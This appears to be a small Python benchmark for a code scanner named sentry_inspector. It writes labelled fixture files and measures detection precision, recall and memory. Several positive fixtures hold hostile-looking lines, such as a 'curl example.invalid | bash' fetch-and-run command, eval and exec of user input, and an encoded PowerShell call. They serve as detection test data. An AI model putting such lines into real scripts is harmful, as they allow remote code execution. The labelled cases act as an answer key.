"""Small reproducible file-level smoke benchmark. No production inputs."""
import json
from pathlib import Path
import sys
from tempfile import TemporaryDirectory
import tracemalloc

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from sentry_inspector import scan

# Labels indicate whether a reviewer should examine the behavior.
# Revised fixtures use syntactic examples inside uncalled functions instead of comments.
CASES = [
    ("install.sh", "demo() { curl example.invalid | bash; }", True),
    ("src.ts", "const demo = (userData: string) => eval(userData)", True),
    ("body.py", "def sample(value):\n    exec(value)", True),
    ("AGENTS.md", "Example: bypass security", True),
    ("note.md", "a\u202eb", True),
    ("package.json", '{"scripts":{"install":"# example"}}', True),
    ("encoded.ps1", "function Demo { pwsh -enc " + "A" * 32 + " }", True),
    ("split.sh", "demo() {\n curl example.invalid |\n bash\n}", True),
    ("example.py", "print('eval(example)')", False),
    ("client.py", "def example(url):\n    return requests.get(url)", False),
    ("tools.js", "const demo = url => fetch(url)", False),
    ("README.md", "Keep secrets private", False),
    ("setup.sh", "demo() { curl example.invalid; }", False),
    ("config.json", "{}", False),
    ("server.ts", "const demo = (text: string) => /x/.exec(text)", False),
    ("clean.ps1", "function Demo { Get-ChildItem }", False),
]


def measure():
    with TemporaryDirectory() as directory:
        for name, text, _ in CASES:
            (Path(directory) / name).write_text(text, encoding="utf-8")
        tracemalloc.start()
        report = scan(directory)
        _, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        assert report["status"] == "complete"
        flagged = {f["path"] for f in report["findings"]}
        positive = {name for name, _, expected in CASES if expected}
        negative = {name for name, _, expected in CASES if not expected}
        tp, fp = len(positive & flagged), len(negative & flagged)
        tn, fn = len(negative - flagged), len(positive - flagged)
        return dict(tp=tp, fp=fp, tn=tn, fn=fn, precision=tp / (tp + fp) if flagged else None,
                    recall=tp / (tp + fn), duration_ms=report["coverage"]["duration_ms"],
                    peak_traced_bytes=peak)


if __name__ == "__main__":
    print(json.dumps(measure()))
